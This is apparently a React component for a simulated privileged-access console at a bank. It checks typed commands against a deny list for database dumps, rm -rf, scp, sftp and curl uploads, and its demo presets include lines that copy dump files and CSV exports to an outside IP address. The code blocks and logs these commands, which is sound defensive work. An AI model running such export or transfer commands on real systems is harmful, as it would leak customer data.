import { useEffect, useRef, useState } from 'react';
import { Clock, Database, Lock, Monitor, Send, ShieldAlert, StopCircle, Terminal } from 'lucide-react';
import { apiFetch } from '../api';
import type { RecordedSession, RequestRecord } from '../types';

function evaluateSimulatedCommand(
  cmd: string,
  protocol: string,
  target: string,
  user: string,
  ticketRef: string,
): { output: string; flagged: boolean; flagReason?: string } {
  const c = cmd.trim();
  const lower = c.toLowerCase();

  if (lower === 'help') {
    if (['ORACLE', 'POSTGRES', 'MYSQL'].includes(protocol)) {
      return {
        output: 'Available SQL commands:\n  SELECT instance_name, status FROM v$instance;\n  SELECT tablespace_name, used_percent FROM dba_tablespace_usage_metrics;\n  SHOW TABLES;\n  EXPDP / GRANT / DROP (monitored & policy-blocked)',
        flagged: false,
      };
    }
    return {
      output: 'Available shell commands:\n  whoami · uname -a · df -h · ls -la · systemctl status\n  cat /etc/bank-pam/session.notice · show firewall policy\n  scp / rm -rf / sudo su (monitored & policy-blocked)',
      flagged: false,
    };
  }
  if (lower === 'whoami') {
    return { output: `${user} (brokered via vault ref · ticket ${ticketRef})`, flagged: false };
  }
  if (lower.includes('expdp') || lower.includes('pg_dump') || lower.includes('mysqldump')) {
    return {
      output: '[PAM BLOCKED] Bulk database export denied by DB Proxy DLP policy.\nIncident event appended to SHA-256 audit ledger.',
      flagged: true,
      flagReason: 'Blocked bulk export',
    };
  }
  if (lower.includes('customer_kyc') || lower.includes('card_pan') || lower.includes('drop table')) {
    return {
      output: '[PAM ALERT] Sensitive financial/KYC schema operation flagged for IS Security review.',
      flagged: true,
      flagReason: 'Sensitive table access',
    };
  }
  if (lower.includes('grant role_cbs_fin_write') || lower.includes('alter role') || lower.includes('rm -rf')) {
    return {
      output: '[PAM BLOCKED] High-risk privilege/destructive command intercepted and logged.',
      flagged: true,
      flagReason: 'Blocked high-risk command',
    };
  }
  if (lower.startsWith('scp ') || lower.startsWith('sftp ') || lower.includes('curl -f')) {
    return {
      output: '[PAM BLOCKED] Outbound file transfer restricted under banking gateway policy.',
      flagged: true,
      flagReason: 'Blocked outbound transfer',
    };
  }
  if (lower.startsWith('select ') && lower.includes('v$instance')) {
    return { output: 'INSTANCE_NAME    STATUS\n---------------- ------------\nCBSPRD1          OPEN', flagged: false };
  }
  if (lower.includes('dba_tablespace')) {
    return { output: 'TABLESPACE_NAME  USED_PERCENT\n---------------- ------------\nCBS_TXN_DATA     78.4\nCBS_AUDIT_IDX    54.2', flagged: false };
  }
  if (lower === 'show tables;' || lower === 'show tables') {
    return { output: 'Tables_in_app:\n  batch_checkpoints\n  posting_queue_health\n  recon_summary', flagged: false };
  }
  if (lower === 'df -h') {
    return { output: 'Filesystem      Size  Used Avail Use% Mounted on\n/dev/nvme0n1p1  500G  186G  314G  37% /opt/bank\n/dev/nvme0n2p1  100G   31G   69G  31% /var/log', flagged: false };
  }
  if (lower.startsWith('ls')) {
    return { output: 'drwxr-xr-x 4 root root 4096 Jan 01 08:00 config\n-rw-r----- 1 root ops  2048 Jan 01 07:45 healthcheck.log\n-rw-r--r-- 1 root root  412 Jan 01 07:00 pam-session.notice', flagged: false };
  }
  if (lower.includes('systemctl status')) {
    return { output: `● ${target} core service\n   Active: active (running)\n   Broker Session: Verified (${ticketRef})`, flagged: false };
  }
  if (lower.includes('uname')) {
    return { output: `Linux ${target} 5.14.0-427.el9.x86_64 #1 SMP x86_64 GNU/Linux`, flagged: false };
  }
  if (lower.includes('cat /etc/bank-pam')) {
    return { output: `All keystrokes and outputs are hashed to WORM archive.\nApproved ticket: ${ticketRef} · Operator: ${user}`, flagged: false };
  }
  if (lower.includes('show firewall')) {
    return { output: 'config firewall policy\n  edit 108\n    set name "DR-VAULT-REPL"\n    set action accept\n    set logtraffic all\n  next\nend', flagged: false };
  }
  if (lower.includes('get-service') || lower.includes('ipconfig')) {
    return { output: 'Windows Bastion PowerShell\nName              Status\n----              ------\nPamAgentSvc       Running\nW32Time           Running\nWinRM             Running', flagged: false };
  }
  return { output: `[${protocol} @ ${target}] Executed safely and logged: ${c}`, flagged: false };
}

function formatRemaining(expiresAt: string | null, nowMs: number): string {
  if (!expiresAt) return 'Active';
  const diff = Math.max(0, new Date(expiresAt).getTime() - nowMs);
  const mins = Math.floor(diff / 60_000);
  const secs = Math.floor((diff % 60_000) / 1000);
  return `${String(mins).padStart(2, '0')}:${String(secs).padStart(2, '0')}`;
}

export function SessionSimulatorModal({
  session,
  grant,
  onClose,
  onSessionUpdated,
  onNotify,
}: {
  session: RecordedSession | null;
  grant: RequestRecord | null;
  onClose: () => void;
  onSessionUpdated: (updated: RecordedSession) => Promise<void>;
  onNotify: (msg: string, tone?: 'info' | 'success' | 'error') => void;
}) {
  const [input, setInput] = useState('');
  const [busy, setBusy] = useState(false);
  const [nowMs, setNowMs] = useState(Date.now());
  const scrollRef = useRef<HTMLDivElement>(null);

  useEffect(() => {
    if (!session) return;
    const t = window.setInterval(() => setNowMs(Date.now()), 1000);
    return () => window.clearInterval(t);
  }, [session]);

  useEffect(() => {
    if (scrollRef.current) {
      scrollRef.current.scrollTop = scrollRef.current.scrollHeight;
    }
  }, [session?.commands.length]);

  if (!session) return null;

  const isDb = ['ORACLE', 'POSTGRES', 'MYSQL'].includes(session.protocol);
  const isRdp = session.protocol === 'RDP';
  const presets = isDb
    ? [
        'SELECT instance_name, status FROM v$instance;',
        'SELECT tablespace_name, used_percent FROM dba_tablespace_usage_metrics;',
        "SELECT * FROM cbs_core.customer_kyc WHERE branch='001';",
        'EXPDP cbs_core/**** tables=customer_kyc directory=EXT_DUMP',
      ]
    : isRdp
    ? ['whoami', 'Get-Service PamAgentSvc', 'ipconfig /all', 'scp C:\\export.csv 197.156.72.18:/tmp']
    : ['whoami', 'df -h', 'systemctl status', 'cat /etc/bank-pam/session.notice', 'scp /tmp/dump.tar user@197.156.72.18:/tmp'];

  async function runCommand(cmdText: string) {
    if (!session || !cmdText.trim() || busy) return;
    setBusy(true);
    try {
      const result = evaluateSimulatedCommand(cmdText, session.protocol, session.target, session.user, session.ticketRef);
      const updated = await apiFetch<RecordedSession>(`/api/v1/sessions/${session.id}/command`, {
        method: 'POST',
        body: JSON.stringify({
          command: cmdText.trim(),
          output: result.output,
          flagged: result.flagged,
          flagReason: result.flagReason,
        }),
      });
      setInput('');
      await onSessionUpdated(updated);
      if (result.flagged) {
        onNotify(`Policy alert triggered: ${result.flagReason}`, 'error');
      }
    } catch (err) {
      onNotify(err instanceof Error ? err.message : 'Command failed', 'error');
    } finally {
      setBusy(false);
    }
  }

  async function handleCloseSession(mode: 'disconnect' | 'terminate') {
    if (!session) return;
    try {
      await apiFetch(`/api/v1/sessions/${session.id}/terminate`, {
        method: 'POST',
        body: JSON.stringify({ mode }),
      });
      onNotify(
        mode === 'disconnect'
          ? `Session ${session.id} disconnected and sealed to WORM playback archive.`
          : `Session ${session.id} force-terminated via gateway.`,
        'success',
      );
      onClose();
    } catch (err) {
      onNotify(err instanceof Error ? err.message : 'Failed to close session', 'error');
    }
  }

  const HeaderIcon = isDb ? Database : isRdp ? Monitor : Terminal;

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/75 backdrop-blur-[2px] p-4 no-print">
      <div className="w-full max-w-4xl h-[82vh] max-h-[720px] bg-[#0a0f1b] border border-[#263a5e] rounded-xl shadow-2xl flex flex-col overflow-hidden">
        {/* Brokered Session Header */}
        <div className="px-5 py-3.5 bg-[#0f1625] border-b border-[#1e2d48] flex flex-wrap items-center justify-between gap-3">
          <div className="flex items-center gap-3 min-w-0">
            <div className="w-9 h-9 rounded-lg bg-blue-600/20 border border-blue-500/40 flex items-center justify-center shrink-0">
              <HeaderIcon size={17} className="text-blue-400" />
            </div>
            <div className="min-w-0">
              <div className="text-sm font-semibold text-white font-mono truncate">
                {session.protocol} · {session.target}
              </div>
              <div className="text-[11px] text-slate-400 flex flex-wrap items-center gap-2">
                <span>{session.user}</span>
                <span aria-hidden="true">·</span>
                <span>{session.gatewayNode}</span>
                <span aria-hidden="true">·</span>
                <span className="font-mono">{session.ticketRef}</span>
              </div>
            </div>
          </div>

          <div className="flex items-center gap-2.5 shrink-0">
            <span className="inline-flex items-center gap-1.5 text-xs font-mono tabular-nums text-amber-300 px-2.5 py-1 bg-[#141d30] border border-[#243657] rounded-md">
              <Clock size={12} />
              {formatRemaining(grant?.expiresAt ?? null, nowMs)}
            </span>
            <button
              type="button"
              onClick={() => handleCloseSession('disconnect')}
              className="px-3 py-1.5 text-xs font-medium bg-[#182640] hover:bg-[#223456] border border-[#2b426b] text-slate-100 rounded-lg cursor-pointer"
            >
              Disconnect &amp; Save
            </button>
            <button
              type="button"
              onClick={() => handleCloseSession('terminate')}
              className="px-3 py-1.5 text-xs font-medium bg-rose-600/20 hover:bg-rose-600/35 border border-rose-700 text-rose-300 rounded-lg inline-flex items-center gap-1 cursor-pointer"
            >
              <StopCircle size={13} /> Kill
            </button>
          </div>
        </div>

        {/* Security guard strip */}
        <div className="px-5 py-2 bg-[#0c1322] border-b border-[#18243b] text-[11px] text-slate-400 flex flex-wrap items-center justify-between gap-2">
          <span className="inline-flex items-center gap-1.5">
            <Lock size={12} className="text-emerald-400" />
            Zero-exposure vault credential injected · Watermark: {session.user} / {session.sourceIp}
          </span>
          <span className="font-mono text-slate-500">Recording ID: {session.id}</span>
        </div>

        {/* Interactive Console Output */}
        <div ref={scrollRef} className="terminal-screen flex-1 p-5 overflow-y-auto text-xs leading-relaxed space-y-3">
          {isRdp && (
            <div className="bg-[#111c33] border border-[#233759] rounded-lg p-3 mb-3 flex flex-wrap items-center justify-between gap-2 text-[11px] text-slate-300">
              <span className="inline-flex items-center gap-1.5">
                <Monitor size={13} className="text-blue-400" />
                Windows Bastion RDP Console · Clipboard DLP Active · File Transfer Blocked
              </span>
              <span className="font-mono text-emerald-400">NLA Enforced</span>
            </div>
          )}
          {session.commands.map((entry, idx) => (
            <div key={idx}>
              <div className="flex flex-wrap items-center gap-2">
                <span className="text-emerald-400">[{entry.timestamp}]</span>
                <span className="text-blue-300">
                  {isDb ? `SQL@${session.target}>` : isRdp ? `PS C:\\BankOps>` : `${session.user}@${session.target}:~$`}
                </span>
                <span className="text-white font-medium break-all">{entry.command}</span>
              </div>
              <pre
                className={`mt-1 whitespace-pre-wrap pl-3 ${
                  entry.flagged
                    ? 'text-rose-300 bg-rose-950/40 border border-rose-900/70 rounded p-2'
                    : 'text-slate-300'
                }`}
              >
                {entry.output}
              </pre>
            </div>
          ))}
        </div>

        {/* Quick Preset Chips */}
        <div className="px-4 py-2 bg-[#0c1220] border-t border-[#18243b] flex items-center gap-2 overflow-x-auto">
          <span className="text-[11px] text-slate-500 shrink-0">Try:</span>
          {presets.map((p) => (
            <button
              key={p}
              type="button"
              onClick={() => runCommand(p)}
              className="px-2.5 py-1 text-[11px] font-mono bg-[#131d33] hover:bg-[#1b2947] border border-[#223354] text-slate-300 rounded whitespace-nowrap shrink-0 cursor-pointer"
            >
              {p.length > 36 ? `${p.slice(0, 36)}…` : p}
            </button>
          ))}
        </div>

        {/* Command Input */}
        <form
          onSubmit={(e) => {
            e.preventDefault();
            runCommand(input);
          }}
          className="px-4 py-3 bg-[#0f1625] border-t border-[#1e2d48] flex items-center gap-2"
        >
          <span className="font-mono text-xs text-blue-400 shrink-0">
            {isDb ? 'SQL>' : isRdp ? 'PS>' : '$'}
          </span>
          <input
            value={input}
            onChange={(e) => setInput(e.target.value)}
            placeholder={`Type a ${session.protocol} command or "help" (recorded to WORM playback)...`}
            className="flex-1 bg-[#090e1a] border border-[#223454] rounded-lg px-3 py-2 text-xs font-mono text-white placeholder:text-slate-500 focus:outline-none focus:border-blue-500"
          />
          <button
            type="submit"
            disabled={busy || !input.trim()}
            className="px-3.5 py-2 text-xs font-medium bg-blue-600 hover:bg-blue-500 disabled:opacity-50 text-white rounded-lg inline-flex items-center gap-1.5 cursor-pointer shrink-0"
          >
            <Send size={13} /> Run
          </button>
        </form>
        {session.status === 'Flagged' && (
          <div className="px-4 py-1.5 bg-rose-950/70 border-t border-rose-900/70 text-[11px] text-rose-200 flex items-center gap-1.5">
            <ShieldAlert size={12} className="text-rose-400" />
            This session has been flagged by PAM policy and routed to SOC monitoring.
          </div>
        )}
      </div>
    </div>
  );
}
